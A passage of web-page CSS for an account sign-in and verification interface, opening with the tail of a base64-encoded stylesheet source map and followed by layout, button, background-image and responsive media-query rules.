59XHJcblxyXG5cclxuLmNzcy0xdW5ocmJjIHtcclxuICAgIG9wYWNpdHk6IDE7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb24tdGltaW5nLWZ1bmN0aW9uOiBlYXNlO1xyXG4gICAgdHJhbnNpdGlvbi10aW1pbmctZnVuY3Rpb246IGVhc2U7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb246IG9wYWNpdHkgMzAwbXM7XHJcbiAgICB0cmFuc2l0aW9uOiBvcGFjaXR5IDMwMG1zO1xyXG59XHJcblxyXG5cclxuLmNzcy13aGg1ZTUge1xyXG4gICAgb3BhY2l0eTogMTtcclxufVxyXG5cclxuXHJcbi5jc3MtY3MwemFkIHtcclxuICAgIG9wYWNpdHk6IDA7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb24tdGltaW5nLWZ1bmN0aW9uOiBlYXNlO1xyXG4gICAgdHJhbnNpdGlvbi10aW1pbmctZnVuY3Rpb246IGVhc2U7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb246IG9wYWNpdHkgMzUwbXM7XHJcbiAgICB0cmFuc2l0aW9uOiBvcGFjaXR5IDM1MG1zO1xyXG59XHJcblxyXG5cclxuLmNzcy1yaDgzYzItRk9PVEVSX0xJTksge1xyXG4gICAgY29sb3I6ICM2NjY2NjY7XHJcbiAgICAtd2Via2l0LXRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxuICAgIHRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxufVxyXG5cclxuXHJcbi5jc3Mtcmg4M2MyLUZPT1RFUl9MSU5LOmhvdmVyIHtcclxuICAgIGNvbG9yOiAjMzMzMzMzO1xyXG4gICAgLXdlYmtpdC10ZXh0LWRlY29yYXRpb246IHVuZGVybGluZTtcclxuICAgIHRleHQtZGVjb3JhdGlvbjogdW5kZXJsaW5lO1xyXG59XHJcblxyXG5cclxuLmNzcy1yaDgzYzItRk9PVEVSX0xJTks6dmlzaXRlZCB7XHJcbiAgICBjb2xvcjogIzAwNWNiOTtcclxufVxyXG5cclxuXHJcbi5jc3Mtcmg4M2MyLUZPT1RFUl9MSU5LOmZvY3VzIHtcclxuICAgIG91dGxpbmUtb2Zmc2V0OiAycHg7XHJcbiAgICBvdXRsaW5lOiAjMDA1Y2I5IHNvbGlkIDJweDtcclxufVxyXG5cclxuXHJcbi5jc3MtNjU2YXJzLVJvdW5kQmFkZ2Uge1xyXG4gICAgLXdlYmtpdC1hbGlnbi1jb250ZW50OiBjZW50ZXI7XHJcbiAgICAtbXMtZmxleC1saW5lLXBhY2s6IGNlbnRlcjtcclxuICAgIGFsaWduLWNvbnRlbnQ6IGNlbnRlcjtcclxuICAgIC13ZWJraXQtYWxpZ24taXRlbXM6IGNlbnRlcjtcclxuICAgIC13ZWJraXQtYm94LWFsaWduOiBjZW50ZXI7XHJcbiAgICAtbXMtZmxleC1hbGlnbjogY2VudGVyO1xyXG4gICAgYWxpZ24taXRlbXM6IGNlbnRlcjtcclxuICAgIGJhY2tncm91bmQtY29sb3I6ICM4Njg2ODY7XHJcbiAgICBib3JkZXItcmFkaXVzOiA1MCU7XHJcbiAgICBjb2xvcjogI2ZmZmZmZjtcclxuICAgIGRpc3BsYXk6IC13ZWJraXQtaW5saW5lLWJveDtcclxuICAgIGRpc3BsYXk6IC13ZWJraXQtaW5saW5lLWZsZXg7XHJcbiAgICBkaXNwbGF5OiAtbXMtaW5saW5lLWZsZXhib3g7XHJcbiAgICBkaXNwbGF5OiBpbmxpbmUtZmxleDtcclxuICAgIGZvbnQtc2l6ZTogMTJweDtcclxuICAgIGZvbnQtd2VpZ2h0OiBib2xkO1xyXG4gICAgaGVpZ2h0OiAzMnB4O1xyXG4gICAgLXdlYmtpdC1ib3gtcGFjazogY2VudGVyO1xyXG4gICAgLXdlYmtpdC1qdXN0aWZ5LWNvbnRlbnQ6IGNlbnRlcjtcclxuICAgIC1tcy1mbGV4LXBhY2s6IGNlbnRlcjtcclxuICAgIGp1c3RpZnktY29udGVudDogY2VudGVyO1xyXG4gICAgbWluLXdpZHRoOiAzMnB4O1xyXG4gICAgcGFkZGluZzogMCA1cHg7XHJcbiAgICB0ZXh0LWFsaWduOiBjZW50ZXI7XHJcbiAgICB0ZXh0LXRyYW5zZm9ybTogdXBwZXJjYXNlO1xyXG4gICAgdmVydGljYWwtYWxpZ246IGJvdHRvbTtcclxuICAgIGJhY2tncm91bmQtY29sb3I6ICNkMTMyMzk7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFvNnlxMjItUm91bmRCYWRnZSB7XHJcbiAgICBib3JkZXI6IDA7XHJcbiAgICAtd2Via2l0LWNsaXA6IHJlY3QoMCAwIDAgMCk7XHJcbiAgICBjbGlwOiByZWN0KDAgMCAwIDApO1xyXG4gICAgaGVpZ2h0OiAxcHg7XHJcbiAgICBtYXJnaW46IC0xcHg7XHJcbiAgICBvdmVyZmxvdzogaGlkZGVuO1xyXG4gICAgcGFkZGluZzogMDtcclxuICAgIHBvc2l0aW9uOiBhYnNvbHV0ZTtcclxuICAgIHdoaXRlLXNwYWNlOiBub3dyYXA7XHJcbiAgICB3aWR0aDogMXB4O1xyXG59XHJcblxyXG5cclxuLmNzcy00MXpuZWItQmFzZUhlYWRpbmcge1xyXG4gICAgbWFyZ2luOiAwO1xyXG4gICAgZm9udC1zaXplOiAyMnB4O1xyXG4gICAgZm9udC13ZWlnaHQ6IDYwMDtcclxuICAgIGxpbmUtaGVpZ2h0OiAyOHB4O1xyXG4gICAgZm9udC1mYW1pbHk6IFwiTWF2ZW4gUHJvXCIsIFwiSGVsdmV0aWNhIE5ldWVcIiwgXCJIZWx2ZXRpY2FOZXVlXCIsXHJcbiAgICAgICAgSGVsdmV0aWNhLCBBcmlhbCwgc2Fucy1zZXJpZjtcclxufVxyXG5cclxuXHJcbi5jc3MtNDF6bmViLUJhc2VIZWFkaW5nIGxpbmsge1xyXG4gICAgYmFja2dyb3VuZDogbm9uZTtcclxuICAgIGJvcmRlcjogbm9uZTtcclxuICAgIGJvcmRlci1yYWRpdXM6IDA7XHJcbiAgICBjb2xvcjogaW5oZXJpdDtcclxuICAgIGZvbnQtZmFtaWx5OiBpbmhlcml0O1xyXG4gICAgZm9udC1zaXplOiBpbmhlcml0O1xyXG4gICAgZm9udC13ZWlnaHQ6IGluaGVyaXQ7XHJcbiAgICAtd2Via2l0LWxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICAtbW96LWxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICAtbXMtbGV0dGVyLXNwYWNpbmc6IG5vcm1hbDtcclxuICAgIGxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICBsaW5lLWhlaWdodDogaW5oZXJpdDtcclxuICAgIHBhZGRpbmc6IDA7XHJcbiAgICB0ZXh0LWFsaWduOiBpbmhlcml0O1xyXG4gICAgLXdlYmtpdC10ZXh0LWRlY29yYXRpb246IG5vbmU7XHJcbiAgICB0ZXh0LWRlY29yYXRpb246IG5vbmU7XHJcbn1cclxuXHJcblxyXG4uY3NzLTQxem5lYi1CYXNlSGVhZGluZyBsaW5rOmFjdGl2ZSB7XHJcbiAgICBjb2xvcjogaW5oZXJpdDtcclxuICAgIC13ZWJraXQtdGV4dC1kZWNvcmF0aW9uOiBub25lO1xyXG4gICAgdGV4dC1kZWNvcmF0aW9uOiBub25lO1xyXG59XHJcblxyXG5cclxuLmNzcy00MXpuZWItQmFzZUhlYWRpbmcgbGluazpmb2N1cyB7XHJcbiAgICBib3gtc2hhZG93OiBub25lO1xyXG4gICAgb3V0bGluZTogMnB4IHNvbGlkICMyNDYzZDE7XHJcbiAgICBvdXRsaW5lLW9mZnNldDogMnB4O1xyXG59XHJcblxyXG5cclxuLmNzcy00MXpuZWItQmFzZUhlYWRpbmcgbGluazpmb2N1czpub3QoOmZvY3VzLXZpc2libGUpIHtcclxuICAgIG91dGxpbmU6IDA7XHJcbn1cclxuXHJcblxyXG4uY3NzLTQxem5lYi1CYXNlSGVhZGluZyBsaW5rOmZvY3VzLXZpc2libGUge1xyXG4gICAgYm94LXNoYWRvdzogbm9uZTtcclxuICAgIG91dGxpbmU6IDJweCBzb2xpZCAjMjQ2M2QxO1xyXG4gICAgb3V0bGluZS1vZmZzZXQ6IDJweDtcclxufVxyXG5cclxuXHJcbi5jc3MtNDF6bmViLUJhc2VIZWFkaW5nIGxpbmtDdXJzb3Ige1xyXG4gICAgY3Vyc29yOiBwb2ludGVyO1xyXG59XHJcblxyXG5cclxuLmNzcy10Z2k1bjAtQmFzZUhlYWRpbmcge1xyXG4gICAgYmFja2dyb3VuZDogbm9uZTtcclxuICAgIGJvcmRlcjogbm9uZTtcclxuICAgIGJvcmRlci1yYWRpdXM6IDA7XHJcbiAgICBjb2xvcjogaW5oZXJpdDtcclxuICAgIGZvbnQtZmFtaWx5OiBpbmhlcml0O1xyXG4gICAgZm9udC1zaXplOiBpbmhlcml0O1xyXG4gICAgZm9udC13ZWlnaHQ6IGluaGVyaXQ7XHJcbiAgICAtd2Via2l0LWxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICAtbW96LWxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICAtbXMtbGV0dGVyLXNwYWNpbmc6IG5vcm1hbDtcclxuICAgIGxldHRlci1zcGFjaW5nOiBub3JtYWw7XHJcbiAgICBsaW5lLWhlaWdodDogaW5oZXJpdDtcclxuICAgIHBhZGRpbmc6IDA7XHJcbiAgICB0ZXh0LWFsaWduOiBpbmhlcml0O1xyXG4gICAgLXdlYmtpdC10ZXh0LWRlY29yYXRpb246IG5vbmU7XHJcbiAgICB0ZXh0LWRlY29yYXRpb246IG5vbmU7XHJcbn1cclxuXHJcblxyXG4uY3NzLXRnaTVuMC1CYXNlSGVhZGluZzphY3RpdmUge1xyXG4gICAgY29sb3I6IGluaGVyaXQ7XHJcbiAgICAtd2Via2l0LXRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxuICAgIHRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxufVxyXG5cclxuXHJcbi5jc3MtdGdpNW4wLUJhc2VIZWFkaW5nOmZvY3VzIHtcclxuICAgIGJveC1zaGFkb3c6IG5vbmU7XHJcbiAgICBvdXRsaW5lOiAycHggc29saWQgIzI0NjNkMTtcclxuICAgIG91dGxpbmUtb2Zmc2V0OiAycHg7XHJcbn1cclxuXHJcblxyXG4uY3NzLXRnaTVuMC1CYXNlSGVhZGluZzpmb2N1czpub3QoOmZvY3VzLXZpc2libGUpIHtcclxuICAgIG91dGxpbmU6IDA7XHJcbn1cclxuXHJcblxyXG4uY3NzLXRnaTVuMC1CYXNlSGVhZGluZzpmb2N1cy12aXNpYmxlIHtcclxuICAgIGJveC1zaGFkb3c6IG5vbmU7XHJcbiAgICBvdXRsaW5lOiAycHggc29saWQgIzI0NjNkMTtcclxuICAgIG91dGxpbmUtb2Zmc2V0OiAycHg7XHJcbn1cclxuXHJcblxyXG4uY3NzLW5taGN5YS1Gb3JtVW5pdCB7XHJcbiAgICBkaXNwbGF5OiBibG9jaztcclxuICAgIG1hcmdpbjogMjRweCAwO1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbiB7XHJcbiAgICBmb250LXNpemU6IDEycHg7XHJcbiAgICBmb250LXdlaWdodDogNjAwO1xyXG4gICAgbGluZS1oZWlnaHQ6IDE4cHg7XHJcbiAgICAtd2Via2l0LWFsaWduLWl0ZW1zOiBjZW50ZXI7XHJcbiAgICAtd2Via2l0LWJveC1hbGlnbjogY2VudGVyO1xyXG4gICAgLW1zLWZsZXgtYWxpZ246IGNlbnRlcjtcclxuICAgIGFsaWduLWl0ZW1zOiBjZW50ZXI7XHJcbiAgICBib3JkZXItcmFkaXVzOiAycHg7XHJcbiAgICBib3JkZXItY29sb3I6IHRyYW5zcGFyZW50O1xyXG4gICAgYm9yZGVyLXN0eWxlOiBzb2xpZDtcclxuICAgIGJvcmRlci13aWR0aDogMXB4O1xyXG4gICAgY29sb3I6ICMxZTFlMWU7XHJcbiAgICBjdXJzb3I6IHBvaW50ZXI7XHJcbiAgICBkaXNwbGF5OiAtd2Via2l0LWlubGluZS1ib3g7XHJcbiAgICBkaXNwbGF5OiAtd2Via2l0LWlubGluZS1mbGV4O1xyXG4gICAgZGlzcGxheTogLW1zLWlubGluZS1mbGV4Ym94O1xyXG4gICAgZGlzcGxheTogaW5saW5lLWZsZXg7XHJcbiAgICBmb250LWZhbWlseTogXCJNYXZlbiBQcm9cIiwgXCJIZWx2ZXRpY2EgTmV1ZVwiLCBcIkhlbHZldGljYU5ldWVcIixcclxuICAgICAgICBIZWx2ZXRpY2EsIEFyaWFsLCBzYW5zLXNlcmlmO1xyXG4gICAgLXdlYmtpdC1ib3gtcGFjazogY2VudGVyO1xyXG4gICAgLXdlYmtpdC1qdXN0aWZ5LWNvbnRlbnQ6IGNlbnRlcjtcclxuICAgIC1tcy1mbGV4LXBhY2s6IGNlbnRlcjtcclxuICAgIGp1c3RpZnktY29udGVudDogY2VudGVyO1xyXG4gICAgLXdlYmtpdC1sZXR0ZXItc3BhY2luZzogMC42NnB4O1xyXG4gICAgLW1vei1sZXR0ZXItc3BhY2luZzogMC42NnB4O1xyXG4gICAgLW1zLWxldHRlci1zcGFjaW5nOiAwLjY2cHg7XHJcbiAgICBsZXR0ZXItc3BhY2luZzogMC42NnB4O1xyXG4gICAgbWFyZ2luOiAwO1xyXG4gICAgbWluLWhlaWdodDogMjhweDtcclxuICAgIG92ZXJmbG93OiB2aXNpYmxlO1xyXG4gICAgcGFkZGluZzogNHB4IDE0cHg7XHJcbiAgICBwb3NpdGlvbjogcmVsYXRpdmU7XHJcbiAgICB0ZXh0LWFsaWduOiBjZW50ZXI7XHJcbiAgICAtd2Via2l0LXRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxuICAgIHRleHQtZGVjb3JhdGlvbjogbm9uZTtcclxuICAgIHRleHQtdHJhbnNmb3JtOiB1cHBlcmNhc2U7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb24tZHVyYXRpb246IDAuMnM7XHJcbiAgICB0cmFuc2l0aW9uLWR1cmF0aW9uOiAwLjJzO1xyXG4gICAgLXdlYmtpdC10cmFuc2l0aW9uLXByb3BlcnR5OiBiYWNrZ3JvdW5kLWNvbG9yLCBib3JkZXItY29sb3IsXHJcbiAgICAgICAgYm94LXNoYWRvdywgY29sb3I7XHJcbiAgICB0cmFuc2l0aW9uLXByb3BlcnR5OiBiYWNrZ3JvdW5kLWNvbG9yLCBib3JkZXItY29sb3IsIGJveC1zaGFkb3csXHJcbiAgICAgICAgY29sb3I7XHJcbiAgICAtd2Via2l0LXRyYW5zaXRpb24tdGltaW5nLWZ1bmN0aW9uOiBlYXNlO1xyXG4gICAgdHJhbnNpdGlvbi10aW1pbmctZnVuY3Rpb246IGVhc2U7XHJcbiAgICB2ZXJ0aWNhbC1hbGlnbjogbWlkZGxlO1xyXG4gICAgYmFja2dyb3VuZC1jb2xvcjogI2Y5ZjlmOTtcclxuICAgIGJvcmRlci1jb2xvcjogI2NjY2NjYztcclxuICAgIGNvbG9yOiAjMWUxZTFlO1xyXG4gICAgZm9udC1zaXplOiAxM3B4O1xyXG4gICAgbWluLWhlaWdodDogMzRweDtcclxuICAgIG1pbi13aWR0aDogMzRweDtcclxuICAgIHBhZGRpbmc6IDdweCAxOHB4O1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpsYW5nKGphKSxcclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpsYW5nKGtvKSxcclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpsYW5nKHpoKSB7XHJcbiAgICB3aGl0ZS1zcGFjZTogbm93cmFwO1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbiBpbWcge1xyXG4gICAgaGVpZ2h0OiAxNnB4O1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbiBzdmcge1xyXG4gICAgZmlsbDogY3VycmVudENvbG9yO1xyXG4gICAgLXdlYmtpdC10cmFuc2l0aW9uOiBmaWxsIDAuMnMgZWFzZTtcclxuICAgIHRyYW5zaXRpb246IGZpbGwgMC4ycyBlYXNlO1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpob3ZlciBzdmcge1xyXG4gICAgZmlsbDogY3VycmVudGNvbG9yO1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpmb2N1cyB7XHJcbiAgICBib3gtc2hhZG93OiBub25lO1xyXG4gICAgb3V0bGluZTogMnB4IHNvbGlkICMyNDYzZDE7XHJcbiAgICBvdXRsaW5lLW9mZnNldDogMnB4O1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpmb2N1czpub3QoOmZvY3VzLXZpc2libGUpIHtcclxuICAgIG91dGxpbmU6IDA7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFlMTNvMXktQnV0dG9uOmZvY3VzLXZpc2libGUge1xyXG4gICAgYm94LXNoYWRvdzogbm9uZTtcclxuICAgIG91dGxpbmU6IDJweCBzb2xpZCAjMjQ2M2QxO1xyXG4gICAgb3V0bGluZS1vZmZzZXQ6IDJweDtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQsXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQ6aG92ZXIge1xyXG4gICAgY3Vyc29yOiBub3QtYWxsb3dlZDtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b24gc3ZnIHtcclxuICAgIGZpbGw6ICM2NjY2NjY7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFlMTNvMXktQnV0dG9uOmhvdmVyIHtcclxuICAgIGJhY2tncm91bmQtY29sb3I6ICNlOWU5ZTk7XHJcbiAgICBjb2xvcjogIzFlMWUxZTtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246aG92ZXIgc3ZnIHtcclxuICAgIGZpbGw6ICMxZTFlMWU7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFlMTNvMXktQnV0dG9uOmFjdGl2ZSxcclxuLmNzcy0xZTEzbzF5LUJ1dHRvblthcmlhLWV4cGFuZGVkPVwidHJ1ZVwiXSB7XHJcbiAgICBiYWNrZ3JvdW5kLWNvbG9yOiAjZDlkOWQ5O1xyXG4gICAgY29sb3I6ICMxZTFlMWU7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFlMTNvMXktQnV0dG9uOmRpc2FibGVkIHtcclxuICAgIGJhY2tncm91bmQtY29sb3I6ICNmOWY5Zjk7XHJcbiAgICBib3JkZXItY29sb3I6ICNlOWU5ZTk7XHJcbiAgICBjb2xvcjogIzk5OTk5OTtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQ6aG92ZXIge1xyXG4gICAgYmFja2dyb3VuZC1jb2xvcjogI2Y5ZjlmOTtcclxuICAgIGJvcmRlci1jb2xvcjogI2U5ZTllOTtcclxuICAgIGNvbG9yOiAjOTk5OTk5O1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpkaXNhYmxlZCBzdmcge1xyXG4gICAgZmlsbDogIzk5OTk5OTtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQgaW1nIHtcclxuICAgIG9wYWNpdHk6IDAuNTtcclxufVxyXG5cclxuXHJcbi5jc3MteWZ4MXl6LUJ1dHRvbiB7XHJcbiAgICBwb2ludGVyLWV2ZW50czogbm9uZTtcclxufVxyXG4iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>
    <style data-emotion="css-global"></style>
    <style data-emotion="css-global"></style>
    <style data-emotion="css"></style>
    <style>
        .account-server {
            height: 100%
        }

        .site-content,
        #root,
        .authentication {
            height: inherit
        }

        .account-server .site-content {
            background-color: #fff
        }

        .authHeader {
            padding-top: 40px
        }

        .authHeader svg {
            max-width: 150px
        }

        .authMain {
            width: 360px;
            padding-bottom: 20px
        }

        .page-title {
            margin-bottom: 20px
        }

        label.cb_label,
        label.rb_label {
            cursor: pointer
        }

        .authentication-alternative:not(:empty) {
            border-top: 1px solid #ccc
        }

        .activate-new-user-border {
            border-top: 1px solid #ccc
        }

        .image-icon {
            padding-bottom: 40px
        }

        .flex-center {
            margin-left: auto;
            margin-right: auto;
            flex: 0 0 auto
        }

        .flex-body {
            flex: 1 1 auto;
            overflow: inherit
        }

        .footer {
            min-width: 100%
        }

        .hide {
            display: none
        }

        .hide-accessible {
            position: absolute;
            width: 0px;
            height: 0px;
            left: -10000px
        }

        .bottom-padding {
            padding-bottom: 8px
        }

        .upper-case {
            text-transform: uppercase
        }

        .text-muted {
            color: #999;
            font-weight: normal
        }

        .text-center {
            text-align: center
        }

        .text-left {
            text-align: left
        }

        .text-small {
            font-size: 12px
        }

        .text-alert {
            color: #d03238
        }

        .verify-content-bottom-alt {
            display: -webkit-box;
            -webkit-box-orient: vertical;
            -webkit-line-clamp: 4;
            overflow: hidden;
            font-size: 20px
        }

        .verify-content-bottom-free-alt {
            margin-bottom: 90px
        }

        .verify-content-bottom-free-2of5-alt,
        .verify-content-bottom-free-2of3-alt {
            margin-bottom: 48px
        }

        .subtitle-text-alt {
            font-size: 20px
        }

        .verifycode-links-alt {
            font-size: 12px;
            margin-top: 130px;
            margin-bottom: 12px
        }

        .verifycode-links-alt span+span {
            border-left: solid #000 1px;
            padding-left: 5px;
            margin-left: 5px
        }

        .header {
            width: 100%;
            display: flex;
            margin-bottom: 20px
        }

        .consent-checkbox {
            margin-bottom: 10px
        }

        .app-list>div:not(:last-child) {
            padding-bottom: 16px;
            border-bottom: 1px solid #ccc;
            margin-bottom: 16px
        }

        .main-alt {
            flex: 1 auto;
            width: 100%
        }

        .background-image-default-alt {
            background: #fff
        }

        .background-image-free-alt,
        .background-image-free-3of3-alt,
        .background-image-free-2of5-alt,
        .background-image-free-2of3-alt {
            z-index: 9998;
            background: #333 url(http://localhost/ReactApp/dist/cfcc265b6cc34614f049.png) no-repeat top center local;
            -webkit-background-size: 100% 100%;
            -moz-background-size: 100% 100%;
            -o-background-size: 100% 100%;
            background-size: 100% 100%;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%
        }

        .background-image-bandw-alt {
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            height: 100vh
        }

        .background-image-blurred-home-alt {
            background: #333 url(http://localhost/ReactApp/dist/cfcc265b6cc34614f049.png) no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh
        }

        .background-image-blurred-doc-alt {
            background: #333 url(http://localhost/ReactApp/dist/2588046da3cfa95198bc.jpg) no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh
        }

        .container-alt {
            width: 100%;
            left: 0px;
            top: 0px;
            box-sizing: border-box;
            padding-bottom: 20px
        }

        .container-header-alt {
            height: 82px;
            display: flex;
            flex-direction: column;
            justify-content: center
        }

        .logo-alt {
            height: 32px
        }

        .logo-free-alt,
        .logo-free-3of3-alt,
        .logo-free-2of5-alt,
        .logo-free-2of3-alt {
            visibility: hidden
        }

        .logo-blurred-home-alt,
        .logo-blurred-doc-alt {
            margin-top: 24px
        }

        .container-area-alt {
            padding: 0 32px 16px 32px
        }

        .container-area-free-alt,
        .container-area-free-3of3-alt,
        .container-area-free-2of5-alt,
        .container-area-free-2of3-alt {
            padding-top: 28px
        }

        .container-header-default-alt {
            background-color: #fff
        }

        .container-header-bandw-alt {
            background-color: #000
        }

        .background-default-alt {
            background-color: #fff
        }

        .background-bandw-alt {
            background: linear-gradient(black 342px, white 50%)
        }

        .content-area-alt {
            background-color: #fff;
            margin: 0 auto;
            box-shadow: 0px 8px 16px rgba(25, 24, 35, .15);
            border-radius: 4px;
            text-align: center;
            padding: 0px
        }

        .content-area-default-alt {
            max-width: 800px;
            min-height: 584px
        }

        .content-area-bandw-alt {
            max-width: 800px;
            min-height: 534px
        }

        .content-area-blurred-home-alt,
        .content-area-blurred-doc-alt {
            max-width: 800px;
            min-height: 584px
        }

        .content-area-free-alt,
        .content-area-free-3of3-alt,
        .content-area-free-2of5-alt,
        .content-area-free-2of3-alt {
            display: flex;
            flex-direction: row;
            border-radius: 0px;
            max-width: 896px;
            min-height: 530px
        }

        .content-area-left-alt,
        .content-area-right-alt {
            width: 100%
        }

        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt {
            display: flex;
            flex-direction: row;
            max-width: 448px
        }

        .content-area-right-alt {
            display: flex;
            justify-content: center;
            align-items: center;
            background: #d9d9e0
        }

        .content-area-right-panel-doc-image-alt {
            margin: 0px 0px 24px 24px
        }

        .content-area-inner-alt {
            display: flex;
            flex-direction: column;
            align-items: center;
            margin: 0px 24px
        }

        .content-area-inner-free-alt,
        .content-area-inner-free-3of3-alt,
        .content-area-inner-free-2of5-alt,
        .content-area-inner-free-2of3-alt {
            align-items: flex-start;
            margin: 40px 40px 16px 40px;
            width: 368px
        }

        .content-area-inner-blurred-home-alt,
        .content-area-inner-blurred-doc-alt,
        .content-area-inner-bandw-alt {
            padding: 40px 0px 40px
        }

        .content-header-default-alt {
            max-width: 360px;
            padding: 48px 0px 24px
        }

        .content-header-blurred-home-alt,
        .content-header-blurred-doc-alt,
        .content-header-bandw-alt {
            max-width: 336px;
            padding: 20px 0px 0px;
            font-size: 40px
        }

        .content-header-free-alt,
        .content-header-free-3of3-alt,
        .content-header-free-2of5-alt,
        .content-header-free-2of3-alt {
            max-width: 336px
        }

        .content-body-alt {
            width: 100%;
            max-width: 336px;
            padding: 0px
        }

        .content-body-free-alt,
        .content-body-free-3of3-alt,
        .content-body-free-2of5-alt,
        .content-body-free-2of3-alt {
            margin-top: -12px;
            max-width: 100%
        }

        .break-word {
            overflow-wrap: break-word
        }

        .corner-count-text-alt {
            margin-top: -3px;
            margin-bottom: 24px
        }

        .corner-count-text-free-alt {
            display: none
        }

        .activate-password-alt {
            text-align: left
        }

        .activate-password-free-alt,
        .activate-password-free-3of3-alt {
            margin-top: 48px;
            max-width: 344px
        }

        .password-requirements-sac-alt {
            margin: 8px 0px 30px -13px
        }

        .password-requirements-free-alt {
            margin: 8px 0px 53px -12px
        }

        .keep-together-alt {
            white-space: nowrap
        }

        .text-muted-alt {
            color: #999;
            font-size: 10px;
            line-height: 15px;
            text-align: center
        }

        @media(min-height: 670px) {
            .authHeader {
                padding-top: 128px
            }

            .header {
                margin-bottom: 40px
            }
        }

        @media(max-width: 969px) {
            .content-area-right-alt {
                display: none
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                max-width: 448px
            }
        }

        @media(max-width: 480px) {
            .authHeader {
                padding-top: 10px
            }

            .header>.flex-center {
                margin-left: 20px;
                margin-bottom: 10px
            }

            .authHeader svg {
                max-width: 111px
            }

            .image-icon {
                padding-bottom: 24px
            }

            .header {
                border-bottom: 1px solid #ccc;
                background-color: #fff
            }

            .authMain {
                width: 100%;
                padding-left: 20px;
                padding-right: 20px
            }

            .background-image-blurred-home-alt {
                background: #333 url(http://localhost/ReactApp/dist/0cbe4c3692126c868264.jpg) no-repeat top center fixed
            }

            .background-image-free-alt,
            .background-image-free-3of3-alt,
            .background-image-free-2of5-alt,
            .background-image-free-2of3-alt {
                background: #fff
            }

            .background-image-blurred-doc-alt {
                background: #333 url(http://localhost/ReactApp/dist/f0c9ece20f7ccd7b71ca.jpg) no-repeat top center fixed
            }

            .container-alt {
                padding-bottom: 0
            }

            .container-area-alt {
                padding: 0
            }

            .container-area-free-alt,
            .container-area-free-3of3-alt,
            .container-area-free-2of5-alt,
            .container-area-free-2of3-alt {
                padding: 0px
            }

            .container-header-free-alt,
            .container-header-free-3of3-alt,
            .container-header-free-2of5-alt,
            .container-header-free-2of3-alt {
                margin: 24px;
                height: auto
            }

            .background-bandw-alt {
                background: linear-gradient(black 83%, white 20%)
            }

            .logo-free-alt,
            .logo-free-3of3-alt,
            .logo-free-2of5-alt,
            .logo-free-2of3-alt {
                visibility: visible
            }

            .content-area-alt {
                min-height: 432px
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                box-shadow: none;
                border-top: 1px solid #ccc;
                height: auto
            }

            .content-area-inner-free-alt,
            .content-area-inner-free-3of3-alt,
            .content-area-inner-free-2of5-alt,
            .content-area-inner-free-2of3-alt {
                margin: 12px 24px 48px 24px;
                width: auto
            }

            .content-header-default-alt,
            .content-header-bandw-alt,
            .content-header-blurred-home-alt,
            .content-header-blurred-doc-alt {
                max-width: 304px;
                padding: 24px 0px 0px
            }

            .content-header-free-alt,
            .content-header-free-3of3-alt,
            .content-header-free-2of5-alt,
            .content-header-free-2of3-alt {
                max-width: 304px
            }

            .corner-count-text-alt {
                margin-bottom: 12px
            }

            .content-body-alt {
                max-width: 304px
            }

            .content-body-free-alt,
            .content-body-free-3of3-alt,
            .content-body-free-2of5-alt,
            .content-body-free-2of3-alt {
